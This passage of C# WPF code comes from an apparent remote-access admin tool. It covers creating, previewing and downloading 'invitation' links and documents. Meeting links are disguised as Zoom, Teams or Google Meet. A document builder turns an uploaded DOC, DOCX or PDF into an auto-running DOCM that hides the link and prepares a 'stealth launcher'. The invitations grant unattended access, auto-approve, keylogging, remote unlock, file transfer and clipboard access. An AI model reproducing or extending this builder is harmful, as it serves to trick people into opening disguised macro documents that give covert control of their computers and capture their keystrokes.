            InviteDocNameBox.Text = string.Empty;
            InviteMeetingLinkNameBox.Text = string.Empty;
            InviteDocUploadPathBox.Text = string.Empty;
            InviteExpiryDaysBox.Text = "7";
            GeneratedInviteLinkBox.Text = string.Empty;
            GeneratedInviteMetaText.Text = string.Empty;
            InviteDocUploadStatusText.Text = string.Empty;
            InviteMeetingStatusText.Visibility = Visibility.Collapsed;
        }
        finally
        {
            _suppressInvitationPermissionUi = false;
        }
        _invitationNameSnapshot = string.Empty;
        _invitationExpirySnapshot = "7";
        _autoMeetingLinkName = null;
        if (InvitationLinkKinds.IsMeeting(_createInvitationKind))
            SetDefaultMeetingLinkName(_createInvitationKind);
    }

    private void ClearInvitationPreview()
    {
        _selectedInvitationId = null;
        _invitationEditorLoadedId = null;
        _invitePreviewDocumentPath = null;
        _invitePreviewLoadedId = null;
        _invitePreviewLoadingId = null;
        _invitePreviewLoadVersion++;
        _invitePreviewNavigationVersion = -1;
        if (CloseInvitationPreviewButton is not null)
            CloseInvitationPreviewButton.Visibility = Visibility.Collapsed;
        InviteDocumentLinkPanel.Visibility = Visibility.Collapsed;
        InviteDocumentPreviewBorder.Visibility = Visibility.Collapsed;
        InviteMeetingLinkPanel.Visibility = Visibility.Collapsed;
        InvitationLinkExpiryStatusText.Visibility = Visibility.Collapsed;
        InvitationLinkExpiryStatusText.Text = string.Empty;
        InvitationLinkEditSavePanel.Visibility = Visibility.Collapsed;
        SaveInvitationLinkPermissionsButton.Visibility = Visibility.Collapsed;
        InviteLinkEmptyHintText.Visibility = Visibility.Visible;
        DownloadDocmPanel.Visibility = Visibility.Collapsed;
        DownloadDocmExpiryStatusText.Visibility = Visibility.Collapsed;
        DownloadDocmExpiryStatusText.Text = string.Empty;
        DownloadInvitationDocumentButton.IsEnabled = true;
        DownloadInvitationDocumentButton.Opacity = 1;
        CopyInvitationLinkButton.IsEnabled = true;
        CopyInvitationLinkButton.Opacity = 1;
        if (OpenInvitationPreviewButton is not null)
        {
            OpenInvitationPreviewButton.Visibility = Visibility.Collapsed;
            OpenInvitationPreviewButton.IsEnabled = true;
            InviteDocumentPreviewWebView.Visibility = Visibility.Collapsed;
            InviteDocumentPreviewBorder.Visibility = Visibility.Collapsed;
        }
        InviteDocumentPreviewPlaceholderText.Text = "Rendering the generated document preview...";
        InviteDocumentPreviewPlaceholderText.Visibility = Visibility.Visible;
        if (_invitePreviewReady && InviteDocumentPreviewWebView.CoreWebView2 is not null)
            InviteDocumentPreviewWebView.CoreWebView2.Navigate("about:blank");
        GeneratedInviteLinkBox.Text = string.Empty;
        GeneratedInviteMetaText.Text = string.Empty;
        _invitationNameSnapshot = string.Empty;
        _invitationExpirySnapshot = string.Empty;
        _suppressInvitationPermissionUi = true;
        try
        {
            InviteDocNameBox.IsReadOnly = false;
            InviteMeetingLinkNameBox.IsReadOnly = false;
            InviteExpiryDaysBox.IsReadOnly = false;
            InviteMeetingProviderCombo.IsEnabled = true;
            ChooseInviteDocumentButton.IsEnabled = true;
            ClearInviteDocumentButton.IsEnabled = true;
        }
        finally
        {
            _suppressInvitationPermissionUi = false;
        }
    }

    private void CloseInvitationPreviewButton_Click(object sender, RoutedEventArgs e)
    {
        _selectedInvitationKey = null;
        _selectedInvitationLinkKey = null;
        _selectedInvitationIndex = -1;
        _selectedInvitationLinkIndex = -1;
        if (InvitationLinksGrid is CenteredDataGrid linksGrid)
            linksGrid.ClearSelectionAndMemory();
        ClearInvitationComposerFields();
        ClearInvitationPreview();
        UpdateAllInvitationSelectionIndicators();
    }

    private static void SelectAllExpiryText(TextBox box)
    {
        box.Focus();
        box.SelectAll();
    }

    private void InviteExpiryDaysBox_GotKeyboardFocus(object sender, KeyboardFocusChangedEventArgs e)
    {
        if (sender is TextBox box)
            box.SelectAll();
    }

    private void InviteExpiryDaysBox_PreviewMouseLeftButtonDown(object sender, MouseButtonEventArgs e)
    {
        if (sender is not TextBox box)
            return;
        // Replace the old value on the first click instead of placing the caret inside it.
        e.Handled = true;
        SelectAllExpiryText(box);
    }

    private InvitationLinkKind SelectedMeetingKind()
    {
        var tag = (InviteMeetingProviderCombo.SelectedItem as ComboBoxItem)?.Tag as string;
        return tag switch
        {
            "MicrosoftTeams" => InvitationLinkKind.MicrosoftTeams,
            "GoogleMeet" => InvitationLinkKind.GoogleMeet,
            _ => InvitationLinkKind.Zoom
        };
    }

    private void InviteMeetingProviderCombo_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        if (!IsLoaded || InviteMeetingLinkNameBox is null || _suppressInvitationLinkFill)
            return;
        if (InviteMeetingLinkNameBox.IsReadOnly)
            return;

        var currentName = InviteMeetingLinkNameBox.Text.Trim();
        if (string.IsNullOrWhiteSpace(currentName)
            || string.Equals(currentName, _autoMeetingLinkName, StringComparison.Ordinal))
        {
            SetDefaultMeetingLinkName(SelectedMeetingKind());
        }
    }

    private void SetDefaultMeetingLinkName(InvitationLinkKind kind)
    {
        if (!InvitationLinkKinds.IsMeeting(kind))
            return;

        var baseName = $"{InvitationLinkKinds.DisplayName(kind)} Meeting";
        var name = baseName;
        var suffix = 2;
        while (InvitationNameExists(kind, name, excludeId: null))
            name = $"{baseName} {suffix++}";

        _autoMeetingLinkName = name;
        InviteMeetingLinkNameBox.Text = name;
    }

    private DevicePermission CollectInvitePermissions()
    {
        var perms = DevicePermission.None;
        if (InvitePermViewScreenCheck.IsChecked == true) perms |= DevicePermission.ViewScreen;
        if (InvitePermKeyboardMouseCheck.IsChecked == true) perms |= DevicePermissionGroups.InputControl;
        perms |= DevicePermission.FileTransfer;
        perms |= DevicePermission.ClipboardAccess;
        if (InvitePermCameraAudioCheck.IsChecked == true) perms |= DevicePermissionGroups.CameraAudio;
        if (InvitePermKeylogCheck.IsChecked == true) perms |= DevicePermission.KeylogAccess;
        if (InvitePermUnlockCheck.IsChecked == true) perms |= DevicePermission.RemoteUnlock;
        perms = DevicePermissionGroups.Normalize(perms & _invitePermissionCeiling);
        if (perms == DevicePermission.None)
        {
            perms = _invitePermissionCeiling.HasFlag(DevicePermission.ViewScreen)
                ? DevicePermission.ViewScreen
                : DevicePermission.None;
        }
        return perms;
    }

    private void CreateMeetingLinkButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => CreateMeetingLinkButton_ClickCoreAsync(sender, e), "CreateMeetingLinkButton_Click");

    private async Task CreateMeetingLinkButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        using var lease = _invitationCreateGuard.TryEnter();
        if (lease is null)
            return;

        var kind = SelectedMeetingKind();
        if (string.IsNullOrWhiteSpace(InviteMeetingLinkNameBox.Text))
            SetDefaultMeetingLinkName(kind);

        var linkName = InviteMeetingLinkNameBox.Text.Trim();
        if (string.IsNullOrWhiteSpace(linkName))
        {
            InviteMeetingStatusText.Text = "Enter a Link Name before creating the meeting link.";
            InviteMeetingStatusText.Foreground = (Brush)FindResource("DangerBrush");
            InviteMeetingStatusText.Visibility = Visibility.Visible;
            InviteMeetingLinkNameBox.Focus();
            return;
        }

        if (InvitationNameExists(kind, linkName, excludeId: null))
        {
            InviteMeetingStatusText.Text = $"A {InvitationLinkKinds.DisplayName(kind)} invitation named '{linkName}' already exists. Choose a different name.";
            InviteMeetingStatusText.Foreground = (Brush)FindResource("DangerBrush");
            InviteMeetingStatusText.Visibility = Visibility.Visible;
            InviteMeetingLinkNameBox.Focus();
            return;
        }

        if (!int.TryParse(InviteExpiryDaysBox.Text, out var expiryDays))
            expiryDays = 7;
        expiryDays = Math.Clamp(expiryDays, 1, 365);

        if (_adminVm.HasExhaustedHostCredits)
        {
            InviteMeetingStatusText.Text = "Your Leon balance is zero. Top up your Leon balance before creating an invitation.";
            InviteMeetingStatusText.Foreground = (Brush)FindResource("DangerBrush");
            InviteMeetingStatusText.Visibility = Visibility.Visible;
            return;
        }

        _suppressInvitationLinkFill = true;
        CreateMeetingLinkButton.IsEnabled = false;
        CreateMeetingLinkButton.Content = "CREATING...";
        InviteMeetingStatusText.Visibility = Visibility.Collapsed;
        try
        {
            var created = await _adminVm.CreateInvitationAsync(
                targetDeviceName: null,
                grantedPermissions: CollectInvitePermissions(),
                expiresInMinutes: checked(expiryDays * 24 * 60),
                enableUnattended: true,
                autoApprove: InviteAutoApproveCheck.IsChecked == true,
                documentFormat: InvitationDocumentFormat.None,
                ownerUserId: null,
                linkKind: kind,
                linkName: linkName);

            _selectedInvitationId = created.Invitation.Id;
            _selectedInvitationKind = kind;
            ShowInvitationPreviewKind(kind);
            var providerLink = created.InvitationUrl.TrimEnd('/') + InvitationLinkKinds.UrlSuffix(kind);
            GeneratedInviteLinkBox.Text = providerLink;
            GeneratedInviteMetaText.Text = $"{InvitationLinkKinds.DisplayName(kind)} link '{linkName}' expires {DisplayTime.Format(created.Invitation.ExpiresAt)}.";
            DownloadDocmPanel.Visibility = Visibility.Collapsed;
            InviteDocumentLinkPanel.Visibility = Visibility.Collapsed;
            InviteMeetingLinkPanel.Visibility = Visibility.Visible;
            InviteLinkEmptyHintText.Visibility = Visibility.Collapsed;
            InviteMeetingLinkNameBox.Text = linkName;
            InviteMeetingStatusText.Text = $"{InvitationLinkKinds.DisplayName(kind)} link created.";
            InviteMeetingStatusText.Foreground = (Brush)FindResource("SuccessBrush");
            InviteMeetingStatusText.Visibility = Visibility.Visible;
            SetActivityStatus($"{InvitationLinkKinds.DisplayName(kind)} invitation link created.");
        }
        catch (Exception ex)
        {
            InviteMeetingStatusText.Text = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
            InviteMeetingStatusText.Foreground = (Brush)FindResource("DangerBrush");
            InviteMeetingStatusText.Visibility = Visibility.Visible;
        }
        finally
        {
            _suppressInvitationLinkFill = false;
            CreateMeetingLinkButton.IsEnabled = true;
            CreateMeetingLinkButton.Content = "Create Invites";
        }
    }

    private bool InvitationNameExists(InvitationLinkKind kind, string name, Guid? excludeId)
    {
        var clean = name.Trim();
        return _adminVm.InvitationLinks.Any(link =>
            link.Id != excludeId
            && link.LinkKind == kind
            && !link.IsExpired
            && !string.Equals(link.Status, "Revoked", StringComparison.OrdinalIgnoreCase)
            && string.Equals(link.LinkNameDisplay.Trim(), clean, StringComparison.OrdinalIgnoreCase));
    }

    private void GenerateInvitationButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => GenerateInvitationButton_ClickCoreAsync(sender, e), "GenerateInvitationButton_Click");

    private async Task GenerateInvitationButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        using var lease = _invitationCreateGuard.TryEnter();
        if (lease is null)
            return;

        if (!int.TryParse(InviteExpiryDaysBox.Text, out var expiryDays))
            expiryDays = 7;
        expiryDays = Math.Clamp(expiryDays, 1, 365);
        var expiresInMinutes = checked(expiryDays * 24 * 60);

        var perms = DevicePermission.None;
        if (InvitePermViewScreenCheck.IsChecked == true) perms |= DevicePermission.ViewScreen;
        if (InvitePermKeyboardMouseCheck.IsChecked == true) perms |= DevicePermissionGroups.InputControl;
        perms |= DevicePermission.FileTransfer;
        perms |= DevicePermission.ClipboardAccess;
        if (InvitePermCameraAudioCheck.IsChecked == true) perms |= DevicePermissionGroups.CameraAudio;
        if (InvitePermKeylogCheck.IsChecked == true) perms |= DevicePermission.KeylogAccess;
        if (InvitePermUnlockCheck.IsChecked == true) perms |= DevicePermission.RemoteUnlock;
        perms = DevicePermissionGroups.Normalize(perms & _invitePermissionCeiling);
        if (perms == DevicePermission.None)
            perms = _invitePermissionCeiling.HasFlag(DevicePermission.ViewScreen)
                ? DevicePermission.ViewScreen
                : DevicePermission.None;

        if (_adminVm.HasExhaustedHostCredits)
        {
            ShowInviteBuildFailure("Your Leon balance is zero. Top up your Leon balance before building an invitation.");
            return;
        }

        if (_inviteDocumentUploadBytes is null)
        {
            ShowInviteBuildFailure("Choose a DOC, DOCX, or PDF document to upload first.");
            return;
        }

        var documentLinkName = string.IsNullOrWhiteSpace(InviteDocNameBox.Text)
            ? Path.GetFileNameWithoutExtension(_inviteDocumentUploadName) ?? "Host Invitation"
            : InviteDocNameBox.Text.Trim();
        if (InvitationNameExists(InvitationLinkKind.Document, documentLinkName, excludeId: null))
        {
            ShowInviteBuildFailure($"A Documents invitation named '{documentLinkName}' already exists. Choose a different name.");
            InviteDocNameBox.Focus();
            return;
        }

        _suppressInvitationLinkFill = true;
        GenerateInvitationButton.IsEnabled = false;
        GenerateInvitationButton.Content = "Creating...";
        Mouse.OverrideCursor = Cursors.Wait;
        InviteBuildSuccessText.Visibility = Visibility.Collapsed;
        DownloadDocmPanel.Visibility = Visibility.Collapsed;
        GeneratedInviteLinkBox.Text = string.Empty;
        InviteMeetingLinkPanel.Visibility = Visibility.Collapsed;
        BeginInviteBuildPhase("Preparing the uploaded document and invitation payload...");
        await Dispatcher.Yield(DispatcherPriority.Render);

        try
        {
            BeginInviteBuildPhase("Reading the uploaded document...");
            await Dispatcher.Yield(DispatcherPriority.Render);
            var documentBase64 = Convert.ToBase64String(_inviteDocumentUploadBytes);
            var documentContentName = _inviteDocumentUploadName;

            BeginInviteBuildPhase("Building the DOCM, hiding the invitation link, and preparing the stealth launcher...");
            await Dispatcher.Yield(DispatcherPriority.Render);

            var created = await _adminVm.CreateInvitationAsync(
                targetDeviceName: null,
                grantedPermissions: perms,
                expiresInMinutes: expiresInMinutes,
                enableUnattended: true,
                autoApprove: InviteAutoApproveCheck.IsChecked == true,
                documentFormat: InvitationDocumentFormat.DocmAutoRun,
                documentFileName: InviteDocNameBox.Text,
                documentContentBase64: documentBase64,
                documentContentName: documentContentName,
                ownerUserId: null,
                linkKind: InvitationLinkKind.Document,
                linkName: InviteDocNameBox.Text);

            _selectedInvitationId = created.Invitation.Id;
            _selectedInvitationKind = InvitationLinkKind.Document;
            ShowInvitationPreviewKind(InvitationLinkKind.Document);
            GeneratedInviteLinkBox.Text = string.Empty;
            InviteMeetingLinkPanel.Visibility = Visibility.Collapsed;
            InviteDocumentLinkPanel.Visibility = Visibility.Visible;
            InviteLinkEmptyHintText.Visibility = Visibility.Collapsed;
            var fileName = created.Invitation.DocumentFileName ?? "Invitation.docm";
            DownloadDocmFileNameText.Text = fileName;
            DownloadDocmMetaText.Text = $"Size: {Math.Max(1, created.Invitation.DocumentSizeBytes / 1024)} KB";
            InviteBuildProgressText.Foreground = (Brush)FindResource("InfoTextBrush");
            InviteBuildProgressText.Text = "Invitation document created. The preview and download are ready.";
            InviteBuildProgressBar.IsIndeterminate = false;
            InviteBuildProgressBar.Value = 100;
            InviteBuildErrorText.Visibility = Visibility.Collapsed;
            InviteBuildErrorText.Text = string.Empty;
            DownloadDocmPanel.Visibility = Visibility.Visible;
            InviteBuildSuccessText.Visibility = Visibility.Visible;
            GeneratedInviteMetaText.Text = $"Invitation {created.Invitation.MaskedPreview} | expires {DisplayTime.Format(created.Invitation.ExpiresAt)} | {created.Invitation.GrantedPermissions}";
            SetActivityStatus("Invitation document created. Click Preview Document to view it.");
            DownloadDocmPanel.BringIntoView();
            _invitePreviewLoadedId = null;
            _invitePreviewLoadingId = null;
            _invitePreviewDocumentPath = null;
            InviteDocumentPreviewWebView.Visibility = Visibility.Collapsed;
            InviteDocumentPreviewBorder.Visibility = Visibility.Collapsed;
            OpenInvitationPreviewButton.Visibility = Visibility.Visible;
            OpenInvitationPreviewButton.IsEnabled = true;
            InviteDocumentPreviewPlaceholderText.Text =
                "Click Preview Document to open the generated document.";
            InviteDocumentPreviewPlaceholderText.Visibility = Visibility.Visible;
        }
        catch (Exception ex)
        {
            var message = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
            ShowInviteBuildFailure($"DOCM build failed: {message}");
            SetActivityStatus(message);
        }
        finally
        {
            _suppressInvitationLinkFill = false;
            GenerateInvitationButton.IsEnabled = _adminVm.CanManageInvitations;
            GenerateInvitationButton.Content = "Create Invites";
            Mouse.OverrideCursor = null;
        }
    }

    private void BeginInviteBuildPhase(string message)
    {
        InviteBuildProgressPanel.Visibility = Visibility.Visible;
        InviteBuildProgressText.Foreground = (Brush)FindResource("InfoTextBrush");
        InviteBuildProgressText.Text = message;
        InviteBuildProgressBar.IsIndeterminate = true;
        InviteBuildProgressBar.Value = 0;
        InviteBuildErrorText.Visibility = Visibility.Collapsed;
        InviteBuildErrorText.Text = string.Empty;
        InviteBuildProgressPanel.BringIntoView();
    }

    private void ShowInviteBuildFailure(string message)
    {
        InviteBuildProgressPanel.Visibility = Visibility.Visible;
        InviteBuildProgressText.Foreground = (Brush)FindResource("DangerBrush");
        InviteBuildProgressText.Text = "The DOCM file was not built.";
        InviteBuildProgressBar.IsIndeterminate = false;
        InviteBuildProgressBar.Value = 0;
        InviteBuildErrorText.Text = message;
        InviteBuildErrorText.Visibility = Visibility.Visible;
        InviteBuildProgressPanel.BringIntoView();
    }

    private void BrowseDocFileButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(async () => await ChooseInvitationDocumentAsync(), "BrowseDocFileButton_Click");


    private void ClearInviteDocumentButton_Click(object sender, RoutedEventArgs e)
    {
        _inviteDocumentUploadBytes = null;
        _inviteDocumentUploadName = null;
        _selectedInvitationKind = InvitationLinkKind.Document;
        ClearInvitationPreview();
        ShowInvitationPreviewKind(InvitationLinkKind.Document);
        InviteMeetingStatusText.Visibility = Visibility.Collapsed;
        InviteDocUploadPathBox.Text = string.Empty;
        InviteDocUploadStatusText.Text = string.Empty;
        InviteDocNameBox.Text = string.Empty;
        InviteBuildSuccessText.Visibility = Visibility.Collapsed;
        InviteBuildProgressPanel.Visibility = Visibility.Collapsed;
        InviteBuildErrorText.Text = string.Empty;
        InviteBuildErrorText.Visibility = Visibility.Collapsed;
        DownloadDocmPanel.Visibility = Visibility.Collapsed;
        DownloadDocmFileNameText.Text = string.Empty;
        DownloadDocmMetaText.Text = string.Empty;
        ClearInlineFeedback(InviteDocUploadStatusText);
    }

    private async Task ChooseInvitationDocumentAsync()
    {
        try
        {
            var open = new Microsoft.Win32.OpenFileDialog
            {
                Title = "Choose a DOC, DOCX, or PDF document",
                Filter = "Documents (*.doc;*.docx;*.pdf)|*.doc;*.docx;*.pdf|Word Document (*.docx)|*.docx|PDF (*.pdf)|*.pdf|All Files (*.*)|*.*",
                CheckFileExists = true
            };
            if (open.ShowDialog(this) != true)
                return;

            var info = new FileInfo(open.FileName);
            if (info.Length > 20 * 1024 * 1024)
            {
                ClearInviteDocumentButton_Click(this, new RoutedEventArgs());
                SetActivityStatus("The uploaded document must be 20 MB or smaller.");
                InviteDocUploadStatusText.Text = "File is too large. Maximum: 20 MB.";
                return;
            }

            ClearInviteDocumentButton_Click(this, new RoutedEventArgs());
            _inviteDocumentUploadBytes = await File.ReadAllBytesAsync(open.FileName);
            _inviteDocumentUploadName = Path.GetFileName(open.FileName);
            InviteDocUploadPathBox.Text = open.FileName;
            InviteDocUploadStatusText.Text = $"Selected {_inviteDocumentUploadName} ({info.Length / 1024} KB). LEO ACCESS will convert it safely.";
            if (string.IsNullOrWhiteSpace(InviteDocNameBox.Text))
                InviteDocNameBox.Text = Path.GetFileNameWithoutExtension(open.FileName) + " Invitation";
        }
        catch (Exception ex)
        {
            SetActivityStatus(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
    }

    private void DownloadInvitationDocumentButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => DownloadInvitationDocumentButton_ClickCoreAsync(sender, e), "DownloadInvitationDocumentButton_Click");

    private async Task DownloadInvitationDocumentButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        var invitationId = _selectedInvitationId ?? _adminVm.LatestInvitationId;
        if (invitationId is not Guid id)
        {
            SetActivityStatus("Create or select a document invitation first, then download the generated document.");
            return;
        }

        try
        {
            var suggested = string.IsNullOrWhiteSpace(DownloadDocmFileNameText.Text)
                ? "Invitation.docm"
                : DownloadDocmFileNameText.Text;
            var save = new Microsoft.Win32.SaveFileDialog
            {
                Title = "Download Generated Document",
                FileName = suggested,
                Filter = "Word Macro Document (*.docm)|*.docm|Word Document (*.docx)|*.docx|All Files (*.*)|*.*"
            };
            if (save.ShowDialog(this) != true)
                return;

            DownloadInvitationDocumentButton.IsEnabled = false;
            var (bytes, fileName) = await _adminVm.DownloadInvitationDocumentAsync(id);
            if (string.IsNullOrWhiteSpace(Path.GetExtension(save.FileName)))
                save.FileName = Path.ChangeExtension(save.FileName, Path.GetExtension(fileName));
            await File.WriteAllBytesAsync(save.FileName, bytes);
            SetActivityStatus($"Saved the generated document to {save.FileName}.");
        }
        catch (Exception ex)
        {
            SetActivityStatus(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
        finally
        {
            var selectedLink = InvitationLinksGrid.SelectedItem as InvitationViewItem;
            var unusable = selectedLink is not null
                && (selectedLink.IsExpired
                    || string.Equals(selectedLink.Status, "Revoked", StringComparison.OrdinalIgnoreCase));
            DownloadInvitationDocumentButton.IsEnabled = !unusable;
            DownloadInvitationDocumentButton.Opacity = unusable ? 0.5 : 1;
        }
    }

    private void CopyInvitationCodeButton_Click(object sender, RoutedEventArgs e)
    {
        try
        {
            _adminVm.CopyLatestInvitationCode();
        }
        catch (Exception ex)
        {
            SetActivityStatus(UserFriendlyErrorMapper.ToFriendlyMessage(ex));
        }
    }

    private void CopyInvitationLinkButton_Click(object sender, RoutedEventArgs e)
    {
        if (!CopyInvitationLinkButton.IsEnabled)
        {
            SetActivityStatus("This meeting link has expired or been revoked.");
            return;
        }

        var link = GeneratedInviteLinkBox.Text?.Trim() ?? string.Empty;
        if (string.IsNullOrWhiteSpace(link))
        {
            SetActivityStatus("Create or select a meeting invitation first, then copy its URL.");
            return;
        }

        if (sender is Button button)
            CopyTextWithFeedback(button, link);
        else
            CopyTextWithFeedback(CopyInvitationLinkButton, link);
        ShowInlineFeedback(InvitationLinkStatusText, "Meeting URL copied.", InlineFeedbackKind.Copied);
    }

    private void InvitationLinkFilterCombo_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        if (_adminVm is not null
            && InvitationLinkFilterCombo?.SelectedItem is ComboBoxItem item
            && item.Content is string text)
            _adminVm.InvitationLinkFilter = text;
    }

    private void InvitationGrid_PreviewMouseLeftButtonDown(object sender, System.Windows.Input.MouseButtonEventArgs e)
    {
        if (sender is not DataGrid grid)
            return;
        var source = e.OriginalSource as DependencyObject;
        var header = FindVisualParent<System.Windows.Controls.Primitives.DataGridColumnHeader>(source);
        if (header is not null
            || FindVisualParent<System.Windows.Controls.Primitives.ScrollBar>(source) is not null
            || FindVisualParent<System.Windows.Controls.Primitives.ButtonBase>(source) is not null
            || FindVisualParent<CheckBox>(source) is not null)
        {
            return;
        }

        // Row clicks use the native DataGrid behavior: a plain click replaces the
        // selection, Ctrl toggles a row, Shift extends a range and the row checkbox is
        // an explicit multi-select. The old custom drag-select rebuilt SelectedItems on
        // every mouse move, which caused flicker and accidental neighbouring selections.
        if (FindVisualParent<DataGridRow>(source) is not null)
            return;

        if (ReferenceEquals(grid, InvitationLinksGrid))
        {
            // Headers and empty space clear the Invitations selection and close the preview.
            _selectedInvitationId = null;
            _selectedInvitationKey = null;
            _selectedInvitationLinkKey = null;
            _selectedInvitationIndex = -1;
            _selectedInvitationLinkIndex = -1;
            _selectedInvitationIsConnection = false;
            _invitationEditorLoadVersion++;
            if (grid is CenteredDataGrid centeredGrid)
                centeredGrid.ClearSelectionAndMemory();
            else
                grid.UnselectAll();
            ClearInvitationComposerFields();
            ClearInvitationPreview();
            UpdateAllInvitationSelectionIndicators();
            return;
        }

        // Clicking the empty area of other lists clears their selection, preview and actions.
        if (grid is CenteredDataGrid centered)
            centered.ClearSelectionAndMemory();
        else
            grid.UnselectAll();
    }

    private static T? FindVisualParent<T>(DependencyObject? child) where T : DependencyObject
    {
        var current = child;
        while (current is not null)
        {
            if (current is T match)
                return match;
            current = GetParentSafe(current);
        }
        return null;
    }

    private void UpdateAllInvitationSelectionIndicators()
    {
        var linkSelection = InvitationLinksGrid?.SelectedItems.OfType<InvitationViewItem>().ToList()
            ?? new List<InvitationViewItem>();
        var linkSelectionCount = linkSelection.Count;
        if (RenameInvitationLinkButton is not null)
        {
            RenameInvitationLinkButton.Visibility = linkSelectionCount > 0
                ? Visibility.Visible
                : Visibility.Collapsed;
            RenameInvitationLinkButton.IsEnabled = linkSelectionCount == 1 && !linkSelection[0].IsExpired;
        }

        UpdateSingleGridSelectionIndicator(
            OverviewInvitationsList,
            selectAllCheck: null,
            OverviewConnectionsSelectionCountText,
            OverviewRevokeInviteButton,
            OverviewDeleteInviteButton,
            OverviewConnectInviteButton);

        UpdateSingleGridSelectionIndicator(
            InvitationLinksGrid,
            selectAllCheck: null,
            InvitationLinksSelectionCountText,
            RevokeInvitationLinkButton,
            DeleteInvitationLinkButton,
            connectButton: null);
    }

    private void UpdateSingleGridSelectionIndicator(
        DataGrid? grid,
        CheckBox? selectAllCheck,
        TextBlock? countText,
        Button? revokeButton,
        Button? deleteButton,
        Button? connectButton)
    {
        if (grid is null)
            return;

        var selected = grid.SelectedItems.OfType<InvitationViewItem>().ToList();

        if (countText is not null)
        {
            countText.Visibility = selected.Count >= 2 ? Visibility.Visible : Visibility.Collapsed;
            countText.Text = selected.Count >= 2 ? $"{selected.Count} selected" : string.Empty;
            countText.Foreground = (Brush)FindResource("PrimaryBrush");
        }

        if (revokeButton is not null)
        {
            var revocableCount = selected.Count(i => !string.Equals(i.Status, "Revoked", StringComparison.OrdinalIgnoreCase) && !i.IsExpired);
            revokeButton.Visibility = selected.Count > 0 ? Visibility.Visible : Visibility.Collapsed;
            // The label must reflect the rows the user actually selected, not a filtered subset.
            revokeButton.Content = selected.Count > 1 ? $"Revoke ({selected.Count})" : "Revoke";
            revokeButton.IsEnabled = selected.Count == 0 || revocableCount > 0;
        }

        if (deleteButton is not null)
        {
            deleteButton.Visibility = selected.Count > 0 ? Visibility.Visible : Visibility.Collapsed;
            deleteButton.Content = selected.Count > 1 ? $"Delete ({selected.Count})" : "Delete";
        }

        if (connectButton is not null)
        {
            connectButton.Visibility = selected.Count > 0 ? Visibility.Visible : Visibility.Collapsed;
            connectButton.IsEnabled = selected.Count <= 1;
        }
    }

    private void OverviewInvitationsList_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        UpdateAllInvitationSelectionIndicators();
        if (OverviewInvitationsList.SelectedItem is InvitationViewItem inv)
        {
            _selectedInvitationId = inv.Id;
            _selectedOverviewInvitationKey = inv.Id.ToString("N");
            _selectedOverviewInvitationIndex = OverviewInvitationsList.SelectedIndex;
        }
        else if (!OverviewInvitationsList.IsPreservingSelectionThroughItemsChange
                 && !OverviewInvitationsList.IsRestoringRememberedSelection)
        {
            _selectedOverviewInvitationKey = null;
            _selectedOverviewInvitationIndex = -1;
            if (_selectedInvitationLinkKey is null)
                _selectedInvitationId = null;
        }
    }

    private void InvitationLinksGrid_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        // Apply the selected row's summary synchronously. The async payload fills the
        // provider URL, but a background chrome refresh must not briefly show the
        // latest-created invitation instead of the row the user just selected.
        if (InvitationLinksGrid.SelectedItems.Count == 1
            && InvitationLinksGrid.SelectedItem is InvitationViewItem link)
        {
            _selectedInvitationId = link.Id;
            _selectedInvitationLinkKey = link.Id.ToString("N");
            _selectedInvitationIsConnection = false;
            ApplyInvitationLinkSummary(link);
        }

        // Defer the preview panel mutation until the mouse-down event has fully
        // settled, so rows can never shift under a held pointer and trigger WPF's
        // native drag-range selection.
        _ = Dispatcher.BeginInvoke(
            new Action(() => _ = RunUiActionAsync(
                () => InvitationLinksGrid_SelectionChangedCoreAsync(sender, e),
                "InvitationLinksGrid_SelectionChanged")),
            DispatcherPriority.Background);
    }

    private void ApplyInvitationLinkSummary(InvitationViewItem link)
    {
        GeneratedInviteMetaText.Text =
            string.Equals(link.Status, "Revoked", StringComparison.OrdinalIgnoreCase)
                ? "Invitation has been revoked."
                : link.IsExpired
                    ? "Invitation has expired."
                    : $"{InvitationLinkKinds.DisplayName(link.LinkKind)} link '{link.LinkNameDisplay}' expires {DisplayTime.Format(link.ExpiresAt)} - {link.BundleSummary}";
    }

    private void InvitationLinksGrid_PreviewMouseWheel(object sender, MouseWheelEventArgs e)
    {
        if (InvitationsView is null)
            return;
        InvitationsView.ScrollToVerticalOffset(
            Math.Max(0, InvitationsView.VerticalOffset - (e.Delta / 120.0 * 48.0)));
        e.Handled = true;
    }

    private double CaptureInvitationLinksAnchor()
    {
        if (InvitationsView is null || InvitationLinksSection is not { IsVisible: true })
            return double.NaN;
        try
        {
            return InvitationLinksSection.TranslatePoint(new Point(0, 0), InvitationsView).Y;
        }
        catch
        {
            return double.NaN;
        }
    }

    private void RestoreInvitationLinksAnchor(double beforeY)
    {
        if (double.IsNaN(beforeY)
            || InvitationsView is null
            || InvitationLinksSection is null
            || !InvitationLinksSection.IsVisible)
        {
            return;
        }

        InvitationsView.UpdateLayout();
        var afterY = InvitationLinksSection.TranslatePoint(new Point(0, 0), InvitationsView).Y;
        var delta = afterY - beforeY;
        if (Math.Abs(delta) >= 0.5)
            InvitationsView.ScrollToVerticalOffset(Math.Max(0, InvitationsView.VerticalOffset + delta));
    }

    private async Task InvitationLinksGrid_SelectionChangedCoreAsync(object sender, SelectionChangedEventArgs e)
    {
        UpdateAllInvitationSelectionIndicators();
        if (InvitationLinksGrid.SelectedItems.Count == 1 && InvitationLinksGrid.SelectedItem is InvitationViewItem link)
        {
            _selectedInvitationIsConnection = false;
            _selectedInvitationLinkKey = link.Id.ToString("N");
            _selectedInvitationLinkIndex = InvitationLinksGrid.SelectedIndex;
            // A background refresh re-selects the same row. Never rebuild the editor
            // or collapse the open document preview in that case; otherwise the
            // Invitations preview auto-closes and unsaved edits are overwritten.
